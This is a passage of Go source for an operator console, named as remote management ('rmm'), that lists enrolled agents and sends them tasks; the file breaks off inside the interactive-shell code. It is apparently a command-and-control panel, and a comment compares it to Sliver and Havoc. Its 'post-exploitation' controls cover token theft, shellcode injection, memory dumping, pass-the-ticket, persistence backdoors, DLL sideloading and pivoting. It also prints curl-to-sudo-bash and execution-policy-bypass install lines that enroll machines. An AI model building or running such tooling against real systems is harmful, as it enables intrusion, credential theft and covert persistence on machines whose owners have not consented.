// Phase 4 operator console (D12: Go html/template + HTMX, no npm).
//
// Auth: a single shared password (-console-pass / RMM_CONSOLE_PASS). When the
// password is EMPTY the console runs open — this keeps the e2e scripts (which
// call /admin/api/v1/* without cookies) working unchanged. When set, every
// /admin/ path except /admin/login and /admin/static/* requires a valid
// session cookie.
//
// Sessions: random 32-byte token -> expiry, kept in memory. HttpOnly,
// SameSite=Strict cookie; 12h TTL. Restarting the server logs operators out,
// which is acceptable for a single-admin console.
package main

import (
	"crypto/rand"
	"crypto/subtle"
	"embed"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"html/template"
	"log"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"

	"rmm/internal/store"
)

//go:embed static/htmx.min.js
var assetsFS embed.FS

const (
	consoleCookie   = "rmm_console"
	consoleSessionT = 12 * time.Hour
)

type console struct {
	password string // "" = auth disabled (open console)
	mu       sync.Mutex
	sessions map[string]time.Time // token -> expiry
	guard    *loginGuard          // per-IP failure throttle for /admin/login
}

func newConsole(password string) *console {
	c := &console{password: password, sessions: map[string]time.Time{}, guard: newLoginGuard()}
	if password == "" {
		log.Printf("console: auth DISABLED (set -console-pass or RMM_CONSOLE_PASS)")
	} else {
		log.Printf("console: auth enabled")
	}
	return c
}

func (c *console) valid(token string) bool {
	if token == "" {
		return false
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	now := time.Now()
	for k, exp := range c.sessions {
		if now.After(exp) {
			delete(c.sessions, k)
		}
	}
	exp, ok := c.sessions[token]
	return ok && now.Before(exp)
}

func (c *console) issue(w http.ResponseWriter, r *http.Request) string {
	b := make([]byte, 32)
	_, _ = rand.Read(b)
	token := hex.EncodeToString(b)
	c.mu.Lock()
	c.sessions[token] = time.Now().Add(consoleSessionT)
	c.mu.Unlock()
	http.SetCookie(w, &http.Cookie{
		Name:     consoleCookie,
		Value:    token,
		Path:     "/",
		HttpOnly: true,
		SameSite: http.SameSiteStrictMode,
		Secure:   r.TLS != nil,
		MaxAge:   int(consoleSessionT.Seconds()),
	})
	return token
}

// middleware guards /admin/ paths when a password is configured.
func (c *console) middleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		p := r.URL.Path
		if c.password == "" ||
			p == "/admin/login" || p == "/admin/logout" ||
			strings.HasPrefix(p, "/admin/static/") {
			next.ServeHTTP(w, r)
			return
		}
		ck, err := r.Cookie(consoleCookie)
		if err == nil && c.valid(ck.Value) {
			next.ServeHTTP(w, r)
			return
		}
		if strings.HasPrefix(r.Header.Get("Accept"), "text/html") {
			http.Redirect(w, r, "/admin/login", http.StatusSeeOther)
			return
		}
		writeErr(w, http.StatusUnauthorized, "console login required")
	})
}

var loginTmpl = template.Must(template.New("login").Parse(`<!doctype html>
<meta charset="utf-8"><title>rmm console login</title>
<body style="font-family:system-ui;display:grid;place-items:center;height:90vh">
<form method="POST" action="/admin/login" style="padding:2rem;border:1px solid #ccc;border-radius:8px">
<h2>rmm console</h2>
{{if .Err}}<p style="color:#c00">{{.Err}}</p>{{end}}
<input type="password" name="password" placeholder="password" autofocus required
       style="padding:.5rem;width:16rem"><br><br>
<button type="submit" style="padding:.5rem 1rem">Log in</button>
</form>`))

func (c *console) handleLogin(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		ip := clientIP(r)
		// Throttle online guessing per IP. A successful login clears the
		// counter, so the legitimate operator is never locked out by their own
		// earlier typos.
		if !c.guard.allowed(ip) {
			w.Header().Set("Retry-After", "600")
			w.WriteHeader(http.StatusTooManyRequests)
			_ = loginTmpl.Execute(w, map[string]any{
				"Err": "too many failed attempts — try again later",
			})
			return
		}
		got := r.FormValue("password")
		if subtle.ConstantTimeCompare([]byte(got), []byte(c.password)) != 1 {
			c.guard.failed(ip)
			_ = loginTmpl.Execute(w, map[string]any{"Err": "wrong password"})
			return
		}
		c.guard.succeeded(ip)
		c.issue(w, r)
		http.Redirect(w, r, "/admin/", http.StatusSeeOther)
		return
	}
	_ = loginTmpl.Execute(w, nil)
}

func (c *console) handleLogout(w http.ResponseWriter, r *http.Request) {
	if ck, err := r.Cookie(consoleCookie); err == nil {
		c.mu.Lock()
		delete(c.sessions, ck.Value)
		c.mu.Unlock()
	}
	http.SetCookie(w, &http.Cookie{Name: consoleCookie, Value: "", Path: "/", MaxAge: -1})
	http.Redirect(w, r, "/admin/login", http.StatusSeeOther)
}

// ---- fleet page ------------------------------------------------------------

type fleetRow struct {
	ID        string
	Hostname  string
	Display   string   // alias if set, else hostname
	Alias     string
	Tags      []string
	OSArch    string
	Version   string
	User      string
	PublicIP  string
	Uptime    string
	LastSeen  string
	Online    bool
	OfflineFor string
}

// rowsTmpl renders one <tr> per agent. It is used both as the standalone HTMX
// fragment and as the named "rows" template inside the full page.
//
// Every action form POSTs and then calls showTask() to open the result drawer,
// so an operator never has to hunt for a task id — the single biggest gap vs.
// Sliver/Havoc, which show output inline per command.
const rowsSrc = `{{range .}}<tr{{if not .Online}} style="background:#fdecea"{{end}}>
<td>{{.ID}}</td><td>{{.Display}}{{range .Tags}} <small style="background:#eef;padding:0 3px;border-radius:3px">{{.}}</small>{{end}}</td><td>{{.OSArch}}</td><td>{{.Version}}</td>
<td>{{.User}}</td><td>{{.PublicIP}}</td><td>{{.Uptime}}</td>
<td>{{if .Online}}<span style="color:#0a0">online</span>{{else}}<span style="color:#c00">offline{{if .OfflineFor}} {{.OfflineFor}}{{end}}</span>{{end}}</td>
<td class="acts">
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="exec">
<input name="cmd" placeholder="command" size="16"><button>exec</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="exec">
<input type="hidden" name="background" value="1"><input name="cmd" placeholder="bg command" size="12"><button>bg</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="ls">
<input name="path" placeholder="/dir" size="9"><button>ls</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="file_get">
<input name="path" placeholder="/path/file" size="12"><button>get</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="file_put">
<input name="path" placeholder="remote path" size="10">
<input name="content" placeholder="text payload" size="8"><button>put</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="proc_list">
<input name="filter" placeholder="proc filter" size="8"><button>ps</button></form>
<form onsubmit="act(event,'{{.ID}}')"><input type="hidden" name="kind" value="service">
<input name="name" placeholder="service" size="8">
<select name="action"><option>restart</option><option>start</option><option>stop</option><option>status</option></select>
<button>svc</button></form>
<button onclick="actKind('{{.ID}}','ifconfig')">net</button>
<button onclick="actKind('{{.ID}}','netstat')">ports</button>
<button onclick="actKind('{{.ID}}','screenshot')">snap</button>
<button onclick="tunnel('{{.ID}}','socks5')">socks</button>
<button onclick="portfwd('{{.ID}}')">fwd</button>
<button onclick="rename('{{.ID}}','{{.Alias}}')">rename</button>
<button onclick="actKind('{{.ID}}','reboot')">reboot</button>
<button onclick="history('{{.ID}}')">history</button>
<button onclick="desktopStart('{{.ID}}')">desktop</button>
<br>
<button onclick="actKind('{{.ID}}','whoami')">whoami</button>
<button onclick="actKind('{{.ID}}','env')">env</button>
<button onclick="actKind('{{.ID}}','mount')">mount</button>
<button onclick="fsPrompt('{{.ID}}','cat')">cat</button>
<button onclick="fsPrompt('{{.ID}}','head')">head</button>
<button onclick="fsPrompt('{{.ID}}','tail')">tail</button>
<button onclick="fsPrompt('{{.ID}}','cd')">cd</button>
<button onclick="actKind('{{.ID}}','pwd')">pwd</button>
<button onclick="twoPathPrompt('{{.ID}}','cp')">cp</button>
<button onclick="twoPathPrompt('{{.ID}}','mv')">mv</button>
<button onclick="fsPrompt('{{.ID}}','mkdir')">mkdir</button>
<button onclick="rmPrompt('{{.ID}}')">rm</button>
<button onclick="chmodPrompt('{{.ID}}')">chmod</button>
<button onclick="grepPrompt('{{.ID}}')">grep</button>
<button onclick="shellStart('{{.ID}}')">shell</button>
<div style="margin-top:4px;padding-top:4px;border-top:1px dashed #ccc">
<strong style="font-size:11px;color:#666">post-exploitation</strong><br>
<button onclick="pidPrompt('{{.ID}}','token_steal')" data-kind="token_steal" title="Identify the owner of a process token">steal</button>
<button onclick="impersonatePrompt('{{.ID}}','impersonate')" data-kind="impersonate" title="Run a command as another user / stolen token">runas</button>
<button onclick="impersonatePrompt('{{.ID}}','psexec')" data-kind="psexec" title="Execute with the highest available privilege">psexec</button>
<button onclick="pidPrompt('{{.ID}}','procdump')" data-kind="procdump" title="Dump process memory">dump</button>
<button onclick="injectPrompt('{{.ID}}')" data-kind="inject" title="Inject shellcode into a process">inject</button>
<button onclick="shellcodePrompt('{{.ID}}')" data-kind="shellcode" title="Execute shellcode in-process">shcode</button>
<button onclick="kerberosPrompt('{{.ID}}')" data-kind="kerberos" title="klist / purge / pass-the-ticket">krb</button>
<button onclick="asmPrompt('{{.ID}}')" data-kind="execute_assembly" title="Execute a .NET assembly">asm</button>
<button onclick="backdoorPrompt('{{.ID}}')" data-kind="backdoor" title="Install / remove / check persistence">persist</button>
<button onclick="sideloadPrompt('{{.ID}}')" data-kind="sideload" title="Stage a library and launch a host app">sideload</button>
<button onclick="registryPrompt('{{.ID}}')" data-kind="registry" title="Query / set / delete registry values">reg</button>
<button onclick="memfilePrompt('{{.ID}}')" data-kind="memfile" title="In-memory file store">memfile</button>
<button onclick="pivotPrompt('{{.ID}}')" data-kind="pivot" title="TCP relay or SOCKS5 proxy on the agent">pivot</button>
<button onclick="wgPrompt('{{.ID}}')" data-kind="wg_portfwd" title="Bring WireGuard up/down and check status">wg</button>
<button onclick="confirmKind('{{.ID}}','migrate','Re-exec the agent detached and exit the old process?')" data-kind="migrate">migrate</button>
</div>
</td></tr>
{{end}}`

var fleetTmpl = template.Must(template.New("rows").Parse(rowsSrc))

// displayName prefers an operator alias, then hostname, then the id.
func displayName(alias, hostname, id string) string {
	if alias != "" {
		return alias
	}
	if hostname != "" {
		return hostname
	}
	return id
}

func humanAgo(d time.Duration) string {
	switch {
	case d < time.Minute:
		return "<1m"
	case d < time.Hour:
		return itoa(int(d.Minutes())) + "m"
	case d < 48*time.Hour:
		return itoa(int(d.Hours())) + "h"
	default:
		return itoa(int(d.Hours()/24)) + "d"
	}
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	return string(b[i:])
}

// handleFleet renders the agent table (also used as the HTMX poll fragment).
func (s *server) handleFleet(w http.ResponseWriter, r *http.Request) {
	agents, err := s.st.ListAgents(r.Context(), "")
	if err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return
	}
	now := time.Now()
	rows := make([]fleetRow, 0, len(agents))
	offline := []string{}
	for _, a := range agents {
		gap := now.Sub(a.LastSeen)
		online := gap <= 3*time.Duration(max(a.HeartbeatSec, 30))*time.Second
		row := fleetRow{
			ID: a.ID, Hostname: a.Hostname,
			Display:  displayName(a.Alias, a.Hostname, a.ID),
			Alias:    a.Alias,
			Tags:     a.Tags,
			OSArch:   a.OS + "/" + a.Arch,
			Version:  a.Version,
			User:     a.User, PublicIP: a.PublicIP,
			Uptime:   humanAgo(time.Duration(a.UptimeSec) * time.Second),
			LastSeen: humanAgo(gap),
			Online:   online,
		}
		if !online && gap > time.Duration(s.alertOfflineMin)*time.Minute {
			row.OfflineFor = "(" + humanAgo(gap) + ")"
			offline = append(offline, a.Hostname+" ("+a.ID+")")
		}
		rows = append(rows, row)
	}
	if r.URL.Query().Get("fragment") == "1" {
		w.Header().Set("Content-Type", "text/html")
		_ = fleetTmpl.Execute(w, rows)
		return
	}
	w.Header().Set("Content-Type", "text/html")
	_ = pageTmpl.Execute(w, struct {
		Rows       []fleetRow
		Offline    []string
		AlertMin   int
		AgentCount int
	}{rows, offline, s.alertOfflineMin, len(agents)})
}

var pageTmpl = template.Must(template.New("page").Parse(`<!doctype html>
<meta charset="utf-8"><title>rmm console</title>
<script src="/admin/static/htmx.min.js"></script>
<style>body{font-family:system-ui;margin:1rem}table{border-collapse:collapse;width:100%}
th,td{border:1px solid #ddd;padding:4px 8px;font-size:.9rem}th{background:#f5f5f5}
form{display:inline}td.acts form{margin:0 2px}td.acts button{padding:2px 6px;font-size:.8rem}
#drawer{position:fixed;right:0;top:0;width:40%;height:100%;background:#fff;border-left:2px solid #333;
box-shadow:-4px 0 12px rgba(0,0,0,.2);transform:translateX(100%);transition:transform .2s;overflow:auto;
padding:1rem;box-sizing:border-box;display:flex;flex-direction:column}
#drawer.open{transform:none}
#drawer h3{margin:.2rem 0}#drawer pre{background:#111;color:#0f0;padding:.5rem;overflow:auto;
white-space:pre-wrap;word-break:break-all;flex:1;font-size:.8rem}
#drawer img{max-width:100%;border:1px solid #ccc}
#drawer .meta{font-size:.8rem;color:#555;margin-bottom:.4rem}
#drawer .x{float:right;cursor:pointer;font-weight:bold}</style>
<h1>rmm console <small>{{.AgentCount}} agents</small>
<a href="/admin/logout" style="float:right">logout</a></h1>
{{if .Offline}}<div style="background:#c00;color:#fff;padding:.5rem;border-radius:4px">
ALERT: offline &gt; {{.AlertMin}}m: {{range .Offline}}{{.}}, {{end}}</div>{{end}}
<details style="margin:.6rem 0;border:1px solid #ddd;border-radius:4px;padding:.5rem">
<summary style="cursor:pointer;font-weight:600">enroll a new agent</summary>
<div style="margin-top:.5rem">
<form onsubmit="enroll(event)" style="display:inline">
org <input name="org" value="default" size="10">
devices <input name="max_devices" value="25" size="3">
ttl(h) <input name="ttl_hours" value="48" size="3">
<button>mint token</button></form>
<div id="enrollOut" style="margin-top:.5rem"></div>
</div>
</details>
<table hx-get="/admin/?fragment=1" hx-trigger="every 15s" hx-swap="innerHTML">
<thead><tr><th>id</th><th>name</th><th>os</th><th>version</th><th>user</th>
<th>public ip</th><th>uptime</th><th>status</th><th>actions</th></tr></thead>
<tbody>{{template "rows" .Rows}}</tbody>
</table>
<div id="drawer"><span class="x" onclick="closeDrawer()">✕</span>
<h3 id="dtitle">result</h3><div class="meta" id="dmeta"></div>
<div id="dbody"><pre>no task selected</pre></div></div>
<script>
function closeDrawer(){document.getElementById('drawer').classList.remove('open');}
// enroll mints a token (or shows the offline command) and renders one-line
// install instructions per OS. This is the operator's whole onboarding flow.
function enroll(ev){
  ev.preventDefault();
  var f=new FormData(ev.target);
  var body={org:f.get('org'),max_devices:parseInt(f.get('max_devices'),10),
            ttl_hours:parseInt(f.get('ttl_hours'),10)};
  fetch('/admin/api/v1/token',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(body)}).then(r=>r.json()).then(j=>{
    var out=document.getElementById('enrollOut');
    if(j.disabled){
      out.innerHTML='<div style="background:#fff4e5;border:1px solid #f0b000;padding:.5rem">'+
        '<strong>Issuer key is offline (D5).</strong><br>Run this where '+
        '<code>~/.rmm/token_ed25519.priv</code> lives, then register the nonce hash:<br>'+
        '<pre style="margin:.4rem 0">'+esc(j.command)+'</pre>'+
        '<small>'+esc(j.note||'')+'</small></div>';
      return;
    }
    var token=j.token, base=location.origin;
    out.innerHTML='<div style="background:#eef7ee;border:1px solid #4a4;padding:.5rem">'+
      '<strong>Token minted</strong> — expires '+esc(j.note||'')+'<br>'+
      '<input id="tokBox" readonly value="'+esc(token)+'" size="60" style="width:100%">'+
      '<button onclick="copyTok()">copy</button>'+
      '<div style="margin-top:.5rem">Install line:</div>'+
      '<pre style="margin:.2rem 0;white-space:pre-wrap">'+
      'linux:   curl -fsSL '+base+'/install/install.sh | sudo bash -s -- --token '+esc(token)+
      '\nwindows: powershell -ExecutionPolicy Bypass -Command "irm '+base+'/install/install.ps1 -OutFile $env:TEMP\\i.ps1; & $env:TEMP\\i.ps1 -Token '+esc(token)+'"'+
      '\nmacos:   see '+base+'/install/build-pkg.sh'+
      '</pre></div>';
  }).catch(e=>{document.getElementById('enrollOut').textContent='error: '+e;});
}
function esc(s){var d=document.createElement('div');d.textContent=s==null?'':s;return d.innerHTML;}
function copyTok(){var b=document.getElementById('tokBox');if(b){b.select();document.execCommand('copy');}}
function openDrawer(title,meta,htmlOrText,isHTML){
  document.getElementById('dtitle').textContent=title;
  document.getElementById('dmeta').textContent=meta;
  var b=document.getElementById('dbody');
  if(isHTML){b.innerHTML=htmlOrText;}
  else{var p=document.createElement('pre');p.textContent=htmlOrText;b.innerHTML='';b.appendChild(p);}
  document.getElementById('drawer').classList.add('open');
}
function actKind(id,kind){
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);
  postAction(f);
}
function act(ev,id){
  ev.preventDefault();
  var f=new FormData(ev.target);f.append('agent_id',id);
  postAction(f);
}
function postAction(f){
  openDrawer('submitting…','','',false);
  fetch('/admin/action',{method:'POST',body:f}).then(r=>{
    if(!r.ok)return r.text().then(t=>{throw new Error(t)});
    return r.json();
  }).then(j=>{ if(j.session){window.open('/admin/api/v1/desktop/'+j.session+'/view','_blank');return;} poll(j.task_id); })
   .catch(e=>openDrawer('error','',''+e,false));
}
function poll(id,tries){
  tries=tries||0;
  fetch('/admin/api/v1/results/'+id).then(r=>{
    if(r.status===404){ if(tries<120){setTimeout(()=>poll(id,tries+1),1000);
      openDrawer('task '+id,'waiting for agent… (try '+tries+')', '',false); return Promise.reject('pending'); }
      throw new Error('timeout'); }
    return r.json();
  }).then(render).catch(e=>{ if(e!=='pending') openDrawer('error','task '+id,''+e,false); });
}
function render(res){
  var meta='exit '+res.exit_code+(res.error?'  error: '+res.error:'');
  if(res.meta){ for(var k in res.meta){ if(res.meta[k]!==null&&res.meta[k]!=='') meta+='  '+k+'='+res.meta[k]; } }
  if(res.data_b64&&res.data_mime&&res.data_mime.indexOf('image/')===0){
    openDrawer('result',meta,'<img src="data:'+res.data_mime+';base64,'+res.data_b64+'">',true);
  }else{
    var t=res.stdout||''; if(res.stderr)t+='\n--- stderr ---\n'+res.stderr;
    openDrawer('result',meta,t,false);
  }
}
function history(id){
  fetch('/admin/api/v1/tasks?agent_id='+encodeURIComponent(id)+'&limit=40').then(r=>r.json()).then(j=>{
    var h='';for(var i=0;i<j.tasks.length;i++){var t=j.tasks[i];
      h+=t.created+'  '+t.kind.padEnd(12)+'  '+(t.has_result?('exit '+t.exit_code):'pending')+'  '+t.id+'\n';}
    openDrawer('history: '+id,'last 40 tasks',h||'(none)',false);
  }).catch(e=>openDrawer('error','',''+e,false));
}
function desktopStart(id){
  fetch('/admin/api/v1/desktop/start',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({agent_id:id})}).then(r=>r.json()).then(j=>{
    if(j.session) window.open('/admin/api/v1/desktop/'+j.session+'/view','_blank');
    else alert(j.error||'desktop start failed');
  });
}
function tunnelStart(id,mode,target){
  var body={agent_id:id,mode:mode}; if(target)body.target=target;
  fetch('/admin/api/v1/tunnel/start',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(body)}).then(r=>r.json()).then(j=>{
    if(j.local){
      var msg='mode='+j.mode+'\nlocal endpoint: '+j.local;
      if(j.mode==='socks5')msg+='\n\nUse as SOCKS5 proxy (no auth):\n  curl --socks5-hostname '+j.local+' https://example.com';
      else msg+='\n\nConnect to '+j.local+' and it relays to the target via the agent.';
      openDrawer('tunnel '+j.session+' ready',mode,msg,false);
    } else alert(j.error||'tunnel start failed');
  });
}
function tunnel(id,mode){ tunnelStart(id,mode,''); }
function portfwd(id){
  var t=prompt('Forward to which host:port (reachable from the agent)?','127.0.0.1:22');
  if(t) tunnelStart(id,'portfwd',t);
}
function rename(id,cur){
  var a=prompt('Alias (blank to use hostname):',cur||'');
  if(a===null)return;
  var tags=prompt('Tags (comma-separated):','');
  fetch('/admin/api/v1/agents/meta',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({agent_id:id,alias:a,tags:(tags||'').split(',').map(s=>s.trim()).filter(Boolean)})})
    .then(r=>{ if(r.ok){ location.reload(); } else r.text().then(t=>alert(t)); });
}
// --- filesystem prompt helpers ---
function fsPrompt(id,kind){
  var p=prompt(kind+' path:',kind==='cd'?'/tmp':'/etc/hostname');
  if(p===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);f.append('path',p);
  if(kind==='head'||kind==='tail')f.append('n','20');
  postAction(f);
}
function twoPathPrompt(id,kind){
  var a=prompt(kind+' src:',''); if(a===null)return;
  var b=prompt(kind+' dst:',''); if(b===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);f.append('src',a);f.append('dst',b);
  postAction(f);
}
function rmPrompt(id){
  var p=prompt('rm path:',''); if(p===null)return;
  var r=confirm('Recursive (remove directories and contents)?');
  var f=new FormData();f.append('agent_id',id);f.append('kind','rm');f.append('path',p);if(r)f.append('recursive','1');
  postAction(f);
}
function chmodPrompt(id){
  var p=prompt('chmod path:',''); if(p===null)return;
  var m=prompt('mode (octal):','644'); if(m===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','chmod');f.append('path',p);f.append('mode',m);
  postAction(f);
}
function grepPrompt(id){
  var p=prompt('grep path (file or dir):','/etc'); if(p===null)return;
  var re=prompt('regex pattern:',''); if(re===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','grep');f.append('path',p);f.append('pattern',re);
  postAction(f);
}
// --- post-exploitation prompt helpers ---
function confirmKind(id,kind,msg){
  if(!confirm(msg))return;
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);
  postAction(f);
}
function pidPrompt(id,kind){
  var p=prompt(kind+' - target pid:',kind==='procdump'?'1':'');
  if(p===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);f.append('pid',p);
  if(kind==='procdump'){
    var path=prompt('output path (blank for /tmp/rmm-dump-*):',''); if(path===null)return;
    if(path)f.append('path',path);
    var mb=prompt('max MB:','64'); if(mb===null)return; f.append('max_mb',mb);
  }
  postAction(f);
}
function impersonatePrompt(id,kind){
  var cmd=prompt(kind+' - command to run:','whoami'); if(cmd===null||!cmd)return;
  var args=prompt('args (space separated):',''); if(args===null)return;
  var user=prompt('run as user (blank = use pid token):','root'); if(user===null)return;
  var pid='';
  if(!user){ pid=prompt('pid to steal the token from:',''); if(pid===null)return; }
  var f=new FormData();f.append('agent_id',id);f.append('kind',kind);
  f.append('cmd',cmd);f.append('args',args||'');f.append('user',user||'');f.append('pid',pid||'');
  postAction(f);
}
function injectPrompt(id){
  var pid=prompt('inject - target pid:',''); if(pid===null||!pid)return;
  var path=prompt('shellcode file path on the agent:',''); if(path===null)return;
  var b64='';
  if(!path){ b64=prompt('or paste shellcode as base64:',''); if(b64===null)return; }
  var f=new FormData();f.append('agent_id',id);f.append('kind','inject');
  f.append('pid',pid);f.append('shellcode_path',path||'');f.append('shellcode_b64',b64||'');
  postAction(f);
}
function shellcodePrompt(id){
  var path=prompt('shellcode path on the agent (blank to paste base64):',''); if(path===null)return;
  var b64='';
  if(!path){ b64=prompt('shellcode base64:',''); if(b64===null)return; }
  var args=prompt('args (space separated):',''); if(args===null)return;
  var wait=confirm('Wait for the process to exit? (Cancel = run detached)');
  var f=new FormData();f.append('agent_id',id);f.append('kind','shellcode');
  f.append('path',path||'');f.append('content_b64',b64||'');f.append('args',args||'');
  if(wait)f.append('wait','1');
  postAction(f);
}
function kerberosPrompt(id){
  var action=prompt('kerberos action: klist / purge / ptt','klist'); if(action===null||!action)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','kerberos');f.append('action',action);
  if(action==='ptt'||action==='purge'){
    var file=prompt('ticket cache file (blank to purge all):',''); if(file===null)return;
    f.append('file',file||'');
  }
  postAction(f);
}
function asmPrompt(id){
  var path=prompt('execute-assembly - path to the .NET assembly:',''); if(path===null||!path)return;
  var args=prompt('args (space separated):',''); if(args===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','execute_assembly');
  f.append('path',path);f.append('args',args||'');
  postAction(f);
}
function backdoorPrompt(id){
  var action=prompt('persistence: install / remove / status','status'); if(action===null||!action)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','backdoor');f.append('action',action);
  if(action==='install'){
    var name=prompt('entry name:','rmm-agent'); if(name===null)return;
    var exe=prompt('executable path (blank = this agent binary):',''); if(exe===null)return;
    f.append('name',name||'');f.append('exe',exe||'');
  } else if(action==='remove'||action==='status'){
    var nm=prompt('entry name:','rmm-agent'); if(nm===null)return; f.append('name',nm||'');
  }
  postAction(f);
}
function sideloadPrompt(id){
  var dir=prompt('sideload - directory to stage the library into:','C:\\Windows\\Temp'); if(dir===null||!dir)return;
  var lib=prompt('library file name (e.g. version.dll):',''); if(lib===null||!lib)return;
  var src=prompt('source library path on the agent (blank to paste base64):',''); if(src===null)return;
  var b64='';
  if(!src){ b64=prompt('library base64:',''); if(b64===null)return; }
  var target=prompt('host app to launch (blank to only stage):',''); if(target===null)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','sideload');
  f.append('dir',dir);f.append('lib_name',lib);f.append('source_path',src||'');f.append('content_b64',b64||'');
  if(target){
    f.append('target',target);
    var ta=prompt('host app args:',''); if(ta===null)return; f.append('target_args',ta||'');
    if(confirm('Preload the library into the host (LD_PRELOAD / DYLD_INSERT_LIBRARIES)?'))f.append('preload','1');
  }
  postAction(f);
}
function registryPrompt(id){
  var action=prompt('registry: query / set / delete','query'); if(action===null||!action)return;
  var root=prompt('root (HKLM / HKCU):','HKCU'); if(root===null)return;
  var key=prompt('key path:',keyDefault(action)); if(key===null||!key)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','registry');
  f.append('action',action);f.append('root',root||'HKCU');f.append('key',key);
  if(action==='set'||action==='delete'){
    var name=prompt('value name:',''); if(name===null||!name)return; f.append('name',name);
  }
  if(action==='set'){
    var typ=prompt('type (SZ / EXPAND_SZ / MULTI_SZ / DWORD / QWORD):','SZ'); if(typ===null)return;
    var val=prompt('value:',''); if(val===null)return;
    f.append('type',typ||'SZ');f.append('value',val);
  }
  postAction(f);
}
function keyDefault(action){ return action==='query'?'Software':'Software\\Rmm'; }
function memfilePrompt(id){
  var action=prompt('memfile: list / write / read / rm','list'); if(action===null||!action)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','memfile');f.append('action',action);
  if(action!=='list'){
    var name=prompt('memfile name:','payload.bin'); if(name===null||!name)return; f.append('name',name);
  }
  if(action==='write'){
    var src=prompt('source path on the agent (blank to paste base64):',''); if(src===null)return;
    if(src)f.append('path',src);
    else{ var b64=prompt('content base64:',''); if(b64===null)return; f.append('content_b64',b64); }
  }
  postAction(f);
}
function pivotPrompt(id){
  var action=prompt('pivot: socks5 (proxy) / start (relay) / list / stop','socks5'); if(action===null||!action)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','pivot');f.append('action',action);
  if(action==='start'){
    var t=prompt('forward to host:port (reachable from the agent):','127.0.0.1:22'); if(t===null||!t)return;
    f.append('target',t);
    var l=prompt('listen address (blank = 0.0.0.0:0):',''); if(l===null)return; f.append('listen',l||'');
  } else if(action==='socks5'){
    var l2=prompt('listen address (blank = 0.0.0.0:0):',''); if(l2===null)return; f.append('listen',l2||'');
  } else if(action==='stop'){
    var l3=prompt('listen address of the pivot to stop:',''); if(l3===null||!l3)return; f.append('listen',l3);
  }
  postAction(f);
}
function wgPrompt(id){
  var action=prompt('WireGuard: up / down / status','status'); if(action===null||!action)return;
  var f=new FormData();f.append('agent_id',id);f.append('kind','wg_portfwd');f.append('action',action);
  if(action==='up'||action==='down'){
    var iface=prompt('interface name:','wg0'); if(iface===null)return; f.append('iface',iface||'wg0');
  }
  if(action==='up'){
    var path=prompt('config file path on the agent (blank to paste config):',''); if(path===null)return;
    if(path)f.append('config_path',path);
    else{ var b64=prompt('WireGuard config (base64):',''); if(b64===null)return; f.append('config_b64',b64); }
  }
  postAction(f);
}
// --- interactive shell (xterm-less: a textarea terminal over the WS relay) ---
function shellStart(id){
  fetch('/admin/api/v1/shell/start',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({agent_id:id,rows:30,cols:100})}).then(r=>r.json()).then(j=>{
    if(!j.session){alert(j.error||'shell start failed');return;}
    openShell(j.session);
  });
}
function openShell(sid){
  var w=window.open('','_blank','width=900,height=560');
  var proto=(location.protocol==='https:')?'wss://':'ws://';
  var ws=new WebSocket(proto+location.host+'/admin/api/v1/shell/'+sid+'/view');
  ws.binaryType='arraybuffer';
  var enc=new TextEncoder(), dec=new TextDecoder();
  w.document.write('<title>shell '+sid+'</title>'+
    '<body style="margin:0;background:#111;color:#0f0;font-family:monospace;font-size:13px">'+
    '<div id="t" style="white-space:pre-wrap;word-break:break-all;padding:6px;height:85vh;overflow:auto"></div>'+
    '<input id="i" style="width:98%;background:#000;color:#0f0;border:1px solid #333;font-family:monospace" autofocus>'+
    '</body>');
  var out=w.document.getElementById('t'), inp=w.document.getElementById('i');
  function write(s){var d=w.document.createElement('span');d.textContent=s;out.appendChild(d);out.scrollTop=out.scrollHeight;}
  inp.addEventListener('keydown',function(e){
    var s=null;
    if(e.key==='Enter')s='\r'; else if(e.key==='Backspace')s='\x7f';
    else if(e.key==='Tab')s='\t'; else if(e.key==='ArrowUp')s='\x1b[A';
    else if(e.key==='ArrowDown')s='\x1b[B'; else if(e.key==='ArrowRight')s='\x1b[C';
    else if(e.key==='ArrowLeft')s='\x1b[D'; else if(e.ctrlKey&&e.key.length===1)s=String.fromCharCode(e.key.toLowerCase().charCodeAt(0)-96);
    else if(e.key.length===1)s=e.key;
    if(s!==null){ws.send(new Uint8Array(enc.encode(s)));e.preventDefault();}
  });
  ws.onmessage=function(ev){
    if(ev.data instanceof ArrayBuffer){write(dec.decode(new Uint8Array(ev.data)));}
